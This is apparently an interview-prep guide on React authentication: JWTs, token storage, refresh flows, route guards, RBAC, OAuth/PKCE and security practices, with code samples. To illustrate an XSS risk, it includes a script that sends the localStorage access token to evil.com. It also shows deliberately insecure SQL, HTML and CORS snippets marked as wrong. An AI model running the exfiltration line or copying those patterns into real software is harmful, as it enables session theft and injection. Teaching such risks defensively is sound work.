# Authentication & Authorization in React

Finance companies handle sensitive data, so authentication questions appear in **90%+ of senior interviews**. Expect deep dives into JWT validation, token refresh, RBAC, session management, and security best practices.

---

## Table of Contents

1. [Authentication vs Authorization](#1-authentication-vs-authorization)
2. [JWT (JSON Web Tokens) Deep Dive](#2-jwt-json-web-tokens-deep-dive)
3. [Token Storage: localStorage vs Cookies vs Memory](#3-token-storage-localstorage-vs-cookies-vs-memory)
4. [Access Token + Refresh Token Pattern](#4-access-token--refresh-token-pattern)
5. [Protected Routes & Route Guards](#5-protected-routes--route-guards)
6. [Role-Based Access Control (RBAC)](#6-role-based-access-control-rbac)
7. [OAuth 2.0 & OpenID Connect Basics](#7-oauth-20--openid-connect-basics)
8. [Session Management](#8-session-management)
9. [Security Best Practices](#9-security-best-practices)
10. [Common Interview Questions](#10-common-interview-questions)

---

## 1. Authentication vs Authorization

| Concept | Definition | Example |
|---------|-----------|---------|
| **Authentication** | Proving *who you are* | Login with email/password |
| **Authorization** | Proving *what you can access* | Admin vs user permissions |

### Interview Pitfall
❌ "JWT is for authentication"  
✅ "JWT is a token format that can carry authentication *and* authorization claims"

---

## 2. JWT (JSON Web Tokens) Deep Dive

### Structure

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c

Header          .Payload              .Signature
```

### Decoded JWT

```json
// Header
{
  "alg": "HS256",
  "typ": "JWT"
}

// Payload (claims)
{
  "sub": "user123",           // Subject (user ID)
  "name": "Alice Smith",      // Custom claim
  "email": "alice@bank.com",
  "role": "admin",            // Authorization claim
  "iat": 1609459200,          // Issued at (Unix timestamp)
  "exp": 1609462800           // Expires at (1 hour later)
}

// Signature (HMAC SHA256)
HMACSHA256(
  base64UrlEncode(header) + "." + base64UrlEncode(payload),
  secret
)
```

### Key Points for Interviews

1. **JWTs are NOT encrypted** — Anyone can decode them (use jwt.io). Don't store secrets in the payload.
2. **Signature prevents tampering** — But only the server can verify it (needs the secret key).
3. **Stateless** — Server doesn't need a database lookup to validate (just verifies signature + expiration).

### Common JWT Claims

```typescript
interface JWTPayload {
  // Standard claims (RFC 7519)
  iss?: string;  // Issuer (who created the token)
  sub: string;   // Subject (user ID)
  aud?: string;  // Audience (who should accept it)
  exp: number;   // Expiration time (Unix timestamp)
  nbf?: number;  // Not before (Unix timestamp)
  iat: number;   // Issued at (Unix timestamp)
  jti?: string;  // JWT ID (unique identifier)

  // Custom claims (application-specific)
  email?: string;
  role?: string | string[];
  permissions?: string[];
  tenantId?: string;  // For multi-tenant systems
}
```

---

## 3. Token Storage: localStorage vs Cookies vs Memory

### Option 1: localStorage (Most Common, Most Vulnerable)

```typescript
// ❌ Vulnerable to XSS — malicious script can steal token
localStorage.setItem('accessToken', jwt);
const token = localStorage.getItem('accessToken');

// Attacker injects script via XSS
<script>
  fetch('https://evil.com/steal', {
    method: 'POST',
    body: localStorage.getItem('accessToken')
  });
</script>
```

**Pros:** Survives page refresh, easy to implement  
**Cons:** Accessible to any JavaScript (XSS risk)  
**Use when:** Building a prototype, internal tools with trusted code

---

### Option 2: HttpOnly Cookies (Most Secure)

```typescript
// Server sets cookie (client JavaScript CANNOT access it)
res.setHeader('Set-Cookie', [
  `accessToken=${jwt}; HttpOnly; Secure; SameSite=Strict; Max-Age=3600; Path=/`,
]);

// Browser automatically sends cookie with every request to same domain
fetch('/api/accounts'); // Cookie sent automatically

// ✅ XSS cannot steal the token
console.log(document.cookie); // accessToken is NOT visible here
```

**Pros:** Protected from XSS, automatic handling  
**Cons:** Vulnerable to CSRF (mitigated with SameSite), harder to use with CORS  
**Use when:** Production finance/healthcare apps, handling sensitive data

**CSRF Protection:**
```typescript
// Use a CSRF token pattern
// 1. Server sends CSRF token in a separate cookie (NOT HttpOnly)
res.setHeader('Set-Cookie', [
  `csrfToken=${randomToken}; Secure; SameSite=Strict`,
  `accessToken=${jwt}; HttpOnly; Secure; SameSite=Strict`,
]);

// 2. Client includes CSRF token in request header
fetch('/api/transfer', {
  method: 'POST',
  headers: {
    'X-CSRF-Token': getCookie('csrfToken'),
  },
  body: JSON.stringify({ amount: 1000 }),
});

// 3. Server validates that header matches cookie
if (req.headers['x-csrf-token'] !== req.cookies.csrfToken) {
  throw new Error('CSRF token mismatch');
}
```

---

### Option 3: Memory (Most Secure, Worst UX)

```typescript
// Store token in React state or module-level variable
let accessToken: string | null = null;

export const authService = {
  setToken(token: string) {
    accessToken = token;
  },
  getToken() {
    return accessToken;
  },
  clearToken() {
    accessToken = null;
  },
};

// ✅ Protected from XSS (not in localStorage/cookies)
// ❌ Lost on page refresh (need silent refresh flow)
```

**Pros:** Most secure (XSS can't steal it)  
**Cons:** Lost on refresh, complex refresh logic needed  
**Use when:** Maximum security required (banking, health records)

---

### Decision Matrix

| Storage | XSS Risk | CSRF Risk | Refresh | Mobile Apps | Recommendation |
|---------|----------|-----------|---------|-------------|----------------|
| **localStorage** | ❌ High | ✅ None | ✅ Survives | ✅ Works | Only for prototypes |
| **HttpOnly Cookie** | ✅ Protected | ⚠️ Medium | ✅ Survives | ❌ Complex | **Best for web** |
| **Memory** | ✅ Protected | ✅ None | ❌ Lost | ✅ Works | Best for SPAs with refresh |

**Interview Answer:**
> "For a production finance app, I'd use **HttpOnly cookies with SameSite=Strict** for the access token, plus a **CSRF token** for state-changing requests. This protects against XSS (most common) and CSRF. For a mobile app or public API, I'd use **memory storage with silent refresh** via a refresh token stored in secure storage."

---

## 4. Access Token + Refresh Token Pattern

### The Problem

```typescript
// Access token with 1-hour expiry
// ❌ User forced to log in every hour (bad UX)

// Access token with 30-day expiry
// ❌ If stolen, attacker has 30 days of access (bad security)
```

### The Solution: Dual Token System

```typescript
interface TokenPair {
  accessToken: string;   // Short-lived (15 min), used for API calls
  refreshToken: string;  // Long-lived (30 days), used to get new access tokens
}
```

### Flow Diagram

```
1. Login
   → Server returns { accessToken (15m), refreshToken (30d) }
   → Store accessToken in memory, refreshToken in HttpOnly cookie

2. API Request
   → Send accessToken in Authorization header
   → If valid → return data
   → If expired → 401 Unauthorized

3. On 401
   → Call /refresh endpoint with refreshToken
   → Server validates refreshToken
   → Returns new accessToken (and optionally new refreshToken)
   → Retry original request with new accessToken

4. On refresh failure
   → Redirect to login (refreshToken expired or revoked)
```

### Implementation

```typescript
// auth.service.ts
class AuthService {
  private accessToken: string | null = null;
  private refreshPromise: Promise<string> | null = null;

  async login(email: string, password: string): Promise<void> {
    const response = await fetch('/api/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      credentials: 'include', // Send cookies
      body: JSON.stringify({ email, password }),
    });

    if (!response.ok) throw new Error('Login failed');

    const { accessToken } = await response.json();
    this.accessToken = accessToken; // Store in memory
    // refreshToken is stored in HttpOnly cookie automatically
  }

  async refresh(): Promise<string> {
    // Prevent multiple simultaneous refresh calls
    if (this.refreshPromise) {
      return this.refreshPromise;
    }

    this.refreshPromise = (async () => {
      const response = await fetch('/api/auth/refresh', {
        method: 'POST',
        credentials: 'include', // Send refreshToken cookie
      });

      if (!response.ok) {
        this.accessToken = null;
        window.location.href = '/login';
        throw new Error('Refresh failed');
      }

      const { accessToken } = await response.json();
      this.accessToken = accessToken;
      return accessToken;
    })();

    try {
      return await this.refreshPromise;
    } finally {
      this.refreshPromise = null;
    }
  }

  getAccessToken(): string | null {
    return this.accessToken;
  }

  async logout(): Promise<void> {
    await fetch('/api/auth/logout', {
      method: 'POST',
      credentials: 'include',
    });
    this.accessToken = null;
  }
}

export const authService = new AuthService();
```

### Axios Interceptor with Auto-Refresh

```typescript
import axios from 'axios';
import { authService } from './auth.service';

const api = axios.create({ baseURL: '/api' });

// Request interceptor: Add access token to every request
api.interceptors.request.use(
  (config) => {
    const token = authService.getAccessToken();
    if (token) {
      config.headers.Authorization = `Bearer ${token}`;
    }
    return config;
  },
  (error) => Promise.reject(error)
);

// Response interceptor: Auto-refresh on 401
api.interceptors.response.use(
  (response) => response,
  async (error) => {
    const originalRequest = error.config;

    // If 401 and not already retrying
    if (error.response?.status === 401 && !originalRequest._retry) {
      originalRequest._retry = true;

      try {
        const newAccessToken = await authService.refresh();
        originalRequest.headers.Authorization = `Bearer ${newAccessToken}`;
        return api(originalRequest); // Retry original request
      } catch (refreshError) {
        return Promise.reject(refreshError);
      }
    }

    return Promise.reject(error);
  }
);

export default api;
```

### React Hook for Token Refresh

```typescript
import { useEffect } from 'react';
import { authService } from './auth.service';

export function useTokenRefresh() {
  useEffect(() => {
    // Decode JWT to get expiry time
    const token = authService.getAccessToken();
    if (!token) return;

    const payload = JSON.parse(atob(token.split('.')[1]));
    const expiresIn = payload.exp * 1000 - Date.now();

    // Refresh 1 minute before expiry
    const refreshTime = expiresIn - 60000;

    if (refreshTime > 0) {
      const timer = setTimeout(() => {
        authService.refresh().catch(console.error);
      }, refreshTime);

      return () => clearTimeout(timer);
    }
  }, [authService.getAccessToken()]);
}
```

---

## 5. Protected Routes & Route Guards

### React Router v6 Pattern

```typescript
// ProtectedRoute.tsx
import { Navigate, Outlet, useLocation } from 'react-router-dom';
import { useAuth } from './useAuth';

interface ProtectedRouteProps {
  requiredRole?: string;
}

export function ProtectedRoute({ requiredRole }: ProtectedRouteProps) {
  const { user, isLoading } = useAuth();
  const location = useLocation();

  if (isLoading) {
    return <Spinner />;
  }

  if (!user) {
    // Redirect to login, save attempted URL
    return <Navigate to="/login" state={{ from: location }} replace />;
  }

  if (requiredRole && user.role !== requiredRole) {
    return <Navigate to="/unauthorized" replace />;
  }

  return <Outlet />; // Render child routes
}

// App.tsx
function App() {
  return (
    <Routes>
      <Route path="/login" element={<LoginPage />} />

      {/* Protected routes */}
      <Route element={<ProtectedRoute />}>
        <Route path="/dashboard" element={<Dashboard />} />
        <Route path="/profile" element={<Profile />} />
      </Route>

      {/* Admin-only routes */}
      <Route element={<ProtectedRoute requiredRole="admin" />}>
        <Route path="/admin" element={<AdminPanel />} />
      </Route>
    </Routes>
  );
}
```

### useAuth Hook

```typescript
import { createContext, useContext, useState, useEffect } from 'react';
import { authService } from './auth.service';

interface User {
  id: string;
  email: string;
  name: string;
  role: string;
}

interface AuthContextValue {
  user: User | null;
  isLoading: boolean;
  login: (email: string, password: string) => Promise<void>;
  logout: () => Promise<void>;
}

const AuthContext = createContext<AuthContextValue | null>(null);

export function AuthProvider({ children }: { children: React.ReactNode }) {
  const [user, setUser] = useState<User | null>(null);
  const [isLoading, setIsLoading] = useState(true);

  useEffect(() => {
    // Check if user is already logged in (on mount)
    const token = authService.getAccessToken();
    if (token) {
      // Decode JWT to get user info
      try {
        const payload = JSON.parse(atob(token.split('.')[1]));
        setUser({
          id: payload.sub,
          email: payload.email,
          name: payload.name,
          role: payload.role,
        });
      } catch {
        authService.logout();
      }
    }
    setIsLoading(false);
  }, []);

  const login = async (email: string, password: string) => {
    await authService.login(email, password);
    const token = authService.getAccessToken();
    if (token) {
      const payload = JSON.parse(atob(token.split('.')[1]));
      setUser({
        id: payload.sub,
        email: payload.email,
        name: payload.name,
        role: payload.role,
      });
    }
  };

  const logout = async () => {
    await authService.logout();
    setUser(null);
  };

  return (
    <AuthContext.Provider value={{ user, isLoading, login, logout }}>
      {children}
    </AuthContext.Provider>
  );
}

export function useAuth() {
  const context = useContext(AuthContext);
  if (!context) throw new Error('useAuth must be used within AuthProvider');
  return context;
}
```

---

## 6. Role-Based Access Control (RBAC)

### Simple Role Check

```typescript
interface User {
  role: 'admin' | 'manager' | 'user';
}

function hasRole(user: User, allowedRoles: User['role'][]): boolean {
  return allowedRoles.includes(user.role);
}

// Usage
{hasRole(user, ['admin', 'manager']) && (
  <button onClick={deleteAccount}>Delete Account</button>
)}
```

### Permission-Based (More Flexible)

```typescript
type Permission =
  | 'users:read'
  | 'users:write'
  | 'transactions:read'
  | 'transactions:write'
  | 'accounts:delete';

interface User {
  id: string;
  role: string;
  permissions: Permission[];
}

const ROLE_PERMISSIONS: Record<string, Permission[]> = {
  admin: [
    'users:read',
    'users:write',
    'transactions:read',
    'transactions:write',
    'accounts:delete',
  ],
  manager: ['users:read', 'transactions:read', 'transactions:write'],
  user: ['transactions:read'],
};

function hasPermission(user: User, required: Permission): boolean {
  return user.permissions.includes(required);
}

// Authorization Hook
function useAuthorization() {
  const { user } = useAuth();

  return {
    can: (permission: Permission) => user && hasPermission(user, permission),
    canAny: (permissions: Permission[]) =>
      user && permissions.some((p) => hasPermission(user, p)),
    canAll: (permissions: Permission[]) =>
      user && permissions.every((p) => hasPermission(user, p)),
  };
}

// Component Usage
function TransactionActions() {
  const { can } = useAuthorization();

  return (
    <div>
      {can('transactions:read') && <ViewButton />}
      {can('transactions:write') && <EditButton />}
    </div>
  );
}

// Higher-Order Component
function withPermission<P extends object>(
  Component: React.ComponentType<P>,
  required: Permission
) {
  return (props: P) => {
    const { can } = useAuthorization();
    if (!can(required)) return <UnauthorizedMessage />;
    return <Component {...props} />;
  };
}

const AdminPanel = withPermission(AdminPanelComponent, 'users:write');
```

### Backend Validation (Critical!)

```typescript
// ⚠️ NEVER trust client-side authorization checks alone
// Always validate on the backend

// API Route
export async function DELETE(request: NextRequest) {
  const user = await validateSession(request);

  if (!user.permissions.includes('accounts:delete')) {
    return NextResponse.json({ error: 'Forbidden' }, { status: 403 });
  }

  // Proceed with delete
  await db.account.delete({ where: { id: accountId } });
  return NextResponse.json({ success: true });
}
```

---

## 7. OAuth 2.0 & OpenID Connect Basics

### OAuth 2.0 Flow (Authorization Code + PKCE)

```
1. User clicks "Login with Google"
   → Redirect to https://accounts.google.com/o/oauth2/v2/auth?
     client_id=YOUR_CLIENT_ID
     &redirect_uri=https://yourapp.com/callback
     &response_type=code
     &scope=openid profile email
     &code_challenge=HASH_OF_CODE_VERIFIER  // PKCE security
     &code_challenge_method=S256

2. User logs in at Google
   → Google redirects back to https://yourapp.com/callback?code=ABC123

3. Your backend exchanges code for tokens
   → POST https://oauth2.googleapis.com/token
     {
       code: 'ABC123',
       client_id: 'YOUR_CLIENT_ID',
       client_secret: 'YOUR_SECRET',  // Kept on server!
       redirect_uri: 'https://yourapp.com/callback',
       code_verifier: 'ORIGINAL_RANDOM_STRING',  // PKCE
       grant_type: 'authorization_code'
     }
   → Response: { access_token, id_token, refresh_token }

4. Decode id_token (JWT) to get user info
   {
     sub: 'google|123456',
     email: 'alice@gmail.com',
     name: 'Alice Smith',
     picture: 'https://...'
   }
```

### React Implementation with Auth0 (Common in Finance)

```typescript
// main.tsx
import { Auth0Provider } from '@auth0/auth0-react';

root.render(
  <Auth0Provider
    domain="your-tenant.auth0.com"
    clientId="YOUR_CLIENT_ID"
    authorizationParams={{
      redirect_uri: window.location.origin,
      audience: 'https://your-api.com',  // For access token
      scope: 'openid profile email offline_access',
    }}
  >
    <App />
  </Auth0Provider>
);

// LoginButton.tsx
import { useAuth0 } from '@auth0/auth0-react';

function LoginButton() {
  const { loginWithRedirect } = useAuth0();
  return <button onClick={() => loginWithRedirect()}>Log In</button>;
}

// ProtectedComponent.tsx
function Dashboard() {
  const { user, isAuthenticated, isLoading, getAccessTokenSilently } = useAuth0();

  if (isLoading) return <Spinner />;
  if (!isAuthenticated) return <Navigate to="/login" />;

  const fetchData = async () => {
    const token = await getAccessTokenSilently();
    const response = await fetch('/api/accounts', {
      headers: { Authorization: `Bearer ${token}` },
    });
    return response.json();
  };

  return <div>Welcome, {user?.name}</div>;
}
```

### OpenID Connect vs OAuth 2.0

| Feature | OAuth 2.0 | OpenID Connect (OIDC) |
|---------|-----------|----------------------|
| Purpose | **Authorization** (delegate access) | **Authentication** (prove identity) |
| Use case | "Allow app X to post on my behalf" | "Log in with Google" |
| Token returned | `access_token` | `access_token` + `id_token` (JWT with user info) |
| User info | Via separate API call | Included in `id_token` |

**Interview tip:** "OIDC is an identity layer on top of OAuth 2.0. OAuth alone doesn't tell you *who* the user is, just that they granted permission. OIDC adds the `id_token` JWT that contains verified user identity."

---

## 8. Session Management

### Server-Side Sessions (Traditional)

```typescript
// Backend stores session in database/Redis
// Client only gets session ID

// Login endpoint
app.post('/login', async (req, res) => {
  const user = await validateCredentials(req.body.email, req.body.password);
  if (!user) return res.status(401).json({ error: 'Invalid credentials' });

  const sessionId = crypto.randomUUID();
  await redis.set(`session:${sessionId}`, JSON.stringify(user), 'EX', 3600);

  res.cookie('sessionId', sessionId, {
    httpOnly: true,
    secure: true,
    sameSite: 'strict',
    maxAge: 3600000,
  });

  res.json({ success: true });
});

// Middleware to validate session
async function requireAuth(req, res, next) {
  const sessionId = req.cookies.sessionId;
  if (!sessionId) return res.status(401).json({ error: 'Unauthorized' });

  const session = await redis.get(`session:${sessionId}`);
  if (!session) return res.status(401).json({ error: 'Session expired' });

  req.user = JSON.parse(session);
  next();
}
```

**Pros:** Can revoke sessions instantly, server controls everything  
**Cons:** Requires database/Redis lookup on every request, harder to scale horizontally

---

### JWT Sessions (Stateless)

```typescript
// No server-side storage needed
// JWT contains all user info

app.post('/login', async (req, res) => {
  const user = await validateCredentials(req.body.email, req.body.password);
  if (!user) return res.status(401).json({ error: 'Invalid credentials' });

  const accessToken = jwt.sign(
    { sub: user.id, email: user.email, role: user.role },
    process.env.JWT_SECRET,
    { expiresIn: '15m' }
  );

  res.json({ accessToken });
});

// Middleware to validate JWT
function requireAuth(req, res, next) {
  const token = req.headers.authorization?.replace('Bearer ', '');
  if (!token) return res.status(401).json({ error: 'Unauthorized' });

  try {
    const payload = jwt.verify(token, process.env.JWT_SECRET);
    req.user = payload;
    next();
  } catch (error) {
    return res.status(401).json({ error: 'Invalid token' });
  }
}
```

**Pros:** No database lookup, scales horizontally easily  
**Cons:** Cannot revoke tokens before expiry (unless you maintain a blacklist)

---

### Hybrid: JWT + Revocation List

```typescript
// Use Redis for revoked tokens only
async function requireAuth(req, res, next) {
  const token = req.headers.authorization?.replace('Bearer ', '');
  if (!token) return res.status(401).json({ error: 'Unauthorized' });

  try {
    const payload = jwt.verify(token, process.env.JWT_SECRET);

    // Check if token is revoked
    const isRevoked = await redis.exists(`revoked:${token}`);
    if (isRevoked) {
      return res.status(401).json({ error: 'Token revoked' });
    }

    req.user = payload;
    next();
  } catch (error) {
    return res.status(401).json({ error: 'Invalid token' });
  }
}

// Logout: Add token to revocation list
app.post('/logout', requireAuth, async (req, res) => {
  const token = req.headers.authorization?.replace('Bearer ', '');
  const payload = jwt.decode(token);

  // Store until token would have expired anyway
  const ttl = payload.exp - Math.floor(Date.now() / 1000);
  await redis.set(`revoked:${token}`, '1', 'EX', ttl);

  res.json({ success: true });
});
```

---

## 9. Security Best Practices

### 1. Use HTTPS Everywhere

```typescript
// ❌ NEVER send tokens over HTTP
fetch('http://api.bank.com/accounts', {
  headers: { Authorization: `Bearer ${token}` },
});

// ✅ Always HTTPS in production
// Enforce in backend
if (req.protocol !== 'https' && process.env.NODE_ENV === 'production') {
  return res.redirect(`https://${req.hostname}${req.url}`);
}
```

### 2. Validate JWTs Properly

```typescript
// ❌ WRONG — Only decoding, not verifying signature
const payload = JSON.parse(atob(token.split('.')[1]));

// ✅ CORRECT — Verify signature and expiry
import jwt from 'jsonwebtoken';

try {
  const payload = jwt.verify(token, process.env.JWT_SECRET, {
    algorithms: ['HS256'],  // Prevent algorithm confusion attack
    issuer: 'your-app',
    audience: 'your-api',
  });
} catch (error) {
  throw new Error('Invalid token');
}
```

### 3. Rotate Secrets Regularly

```typescript
// Support multiple secrets for zero-downtime rotation
const CURRENT_SECRET = process.env.JWT_SECRET;
const PREVIOUS_SECRET = process.env.JWT_SECRET_PREVIOUS;

function verifyToken(token: string) {
  try {
    return jwt.verify(token, CURRENT_SECRET);
  } catch (error) {
    // Try previous secret (during rotation period)
    return jwt.verify(token, PREVIOUS_SECRET);
  }
}
```

### 4. Rate Limit Login Attempts

```typescript
import rateLimit from 'express-rate-limit';

const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 5, // 5 attempts
  message: 'Too many login attempts, try again later',
  standardHeaders: true,
  legacyHeaders: false,
});

app.post('/login', loginLimiter, async (req, res) => {
  // ...login logic
});
```

### 5. Implement CORS Properly

```typescript
import cors from 'cors';

app.use(cors({
  origin: ['https://yourapp.com'], // Whitelist specific domains
  credentials: true, // Allow cookies
  methods: ['GET', 'POST', 'PUT', 'DELETE'],
  allowedHeaders: ['Content-Type', 'Authorization'],
}));

// ❌ NEVER in production
app.use(cors({ origin: '*' })); // Allows any domain!
```

### 6. Sanitize Inputs to Prevent Injection

```typescript
// SQL Injection prevention
// ❌ WRONG
const query = `SELECT * FROM users WHERE email = '${email}'`;

// ✅ CORRECT — Use parameterized queries
const query = 'SELECT * FROM users WHERE email = ?';
db.query(query, [email]);

// XSS Prevention
import DOMPurify from 'dompurify';

// ❌ WRONG
<div dangerouslySetInnerHTML={{ __html: userInput }} />

// ✅ CORRECT
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(userInput) }} />
```

---

## 10. Common Interview Questions

### Q1: "Where would you store a JWT in a React app?"

**Good Answer:**
> "It depends on the security requirements. For a **public-facing finance app**, I'd use **HttpOnly cookies with SameSite=Strict** to protect against XSS, plus a CSRF token for state-changing requests. For an **internal admin tool** with strict CSP, localStorage is acceptable. For **maximum security** (banking, health), I'd store tokens in memory and implement a silent refresh flow with a refresh token in an HttpOnly cookie."

---

### Q2: "How do you handle token expiration gracefully?"

**Good Answer:**
> "I'd use a **dual token system** with a short-lived access token (15 min) and long-lived refresh token (30 days). When the access token expires, an Axios interceptor catches the 401 response, calls the `/refresh` endpoint with the refresh token, gets a new access token, and retries the original request. The user never sees an error. I'd also implement a timer to refresh proactively 1 minute before expiry."

---

### Q3: "How do you revoke a JWT?"

**Good Answer:**
> "Pure JWTs are stateless, so you can't revoke them before expiry. The solutions are:
> 1. **Short expiry + refresh tokens** — Access token expires quickly, refresh token can be blacklisted
> 2. **Token blacklist in Redis** — Store revoked tokens until their expiry time
> 3. **Version number in payload** — Each logout increments `user.tokenVersion`, backend rejects tokens with old version
> 4. **Server-side sessions** — Trade stateless benefits for instant revocation"

---

### Q4: "Explain the difference between authentication and authorization."

**Good Answer:**
> "**Authentication** is proving *who you are* (verifying identity via password, biometrics, etc.). **Authorization** is proving *what you can access* (checking permissions/roles). Example: You authenticate with your bank app using Face ID (authentication), but only admins can access the fraud detection dashboard (authorization). JWTs handle both: the `sub` claim proves identity (authentication), and `role`/`permissions` claims control access (authorization)."

---

### Q5: "How would you implement 'Remember Me' functionality?"

**Good Answer:**
> "I'd issue two different refresh tokens:
> - **Session token** (expires when browser closes or 1 day) — default
> - **Persistent token** (expires in 30 days) — if 'Remember Me' checked
>
> Store the persistent token in a HttpOnly cookie with a long `Max-Age`. On each access token refresh, check if the refresh token is about to expire (< 7 days left) and issue a new one (sliding expiration). This gives good security (can still revoke) while maintaining convenience."

---

### Q6: "What's PKCE in OAuth and why is it important?"

**Good Answer:**
> "**PKCE (Proof Key for Code Exchange)** prevents authorization code interception attacks, especially in mobile/SPA apps where you can't securely store a client secret. The flow:
> 1. Client generates a random `code_verifier` (kept secret)
> 2. Client sends `code_challenge = SHA256(code_verifier)` with auth request
> 3. Auth server returns authorization code
> 4. Client sends code + original `code_verifier` to token endpoint
> 5. Server verifies `SHA256(code_verifier)` matches the stored `code_challenge`
>
> This ensures only the client that initiated the flow can exchange the code for tokens."

---

### Q7: "How do you test authentication flows?"

**Good Answer:**
> "I'd write integration tests for the full flow using a real token (or mock JWT library):
> ```typescript
> describe('Protected Route', () => {
>   it('redirects to login when unauthenticated', () => {
>     render(<ProtectedRoute />);
>     expect(screen.queryByText('Dashboard')).not.toBeInTheDocument();
>     expect(mockNavigate).toHaveBeenCalledWith('/login');
>   });
>
>   it('renders content when authenticated', () => {
>     // Mock useAuth to return a user
>     jest.spyOn(authHooks, 'useAuth').mockReturnValue({
>       user: { id: '1', role: 'admin' },
>       isLoading: false,
>     });
>     render(<ProtectedRoute />);
>     expect(screen.getByText('Dashboard')).toBeInTheDocument();
>   });
> });
> ```
> For backend, I'd test JWT validation, refresh logic, and authorization checks with libraries like `supertest`."

---

### Q8: "What's the risk of putting user roles in a JWT?"

**Good Answer:**
> "The main risk is **stale data**. If you promote a user from 'user' to 'admin', the JWT still says 'user' until it expires (up to 15 minutes with my typical setup). Solutions:
> 1. **Short expiry** (15 min) — limits the staleness window
> 2. **Force re-login on role change** — invalidate all tokens for that user
> 3. **Check role on critical actions** — Backend hits database for current role before sensitive operations
> 4. **Use refresh tokens to sync** — When refreshing, include latest role in new access token
>
> For finance apps, I'd combine 1 and 3: short expiry + backend role check for transfers/deletions."

---

## Summary Checklist for Interviews

✅ **JWT Structure:** Header + Payload + Signature (base64url encoded)  
✅ **Token Storage:** HttpOnly cookies (best for web), memory (best security), localStorage (convenience only)  
✅ **Dual Token System:** Short-lived access token + long-lived refresh token  
✅ **Protected Routes:** React Router guards + useAuth hook  
✅ **RBAC:** Permission-based > role-based for flexibility  
✅ **OAuth 2.0 + OIDC:** Authorization vs authentication, PKCE for SPAs  
✅ **Session Management:** Stateless JWT vs server-side sessions (trade-offs)  
✅ **Security:** HTTPS, proper JWT verification, CORS, rate limiting, input sanitization  
✅ **Token Revocation:** Blacklist in Redis or version numbers  
✅ **Testing:** Mock auth context, test both authenticated and unauthenticated states

---

**Final Interview Tip:**
The key to acing auth questions is **showing trade-off awareness**. Never say "JWT is always best" or "localStorage is fine". Explain *when* and *why* you'd choose each approach based on security requirements, UX needs, and system constraints. Finance interviewers love seeing you consider the full picture.
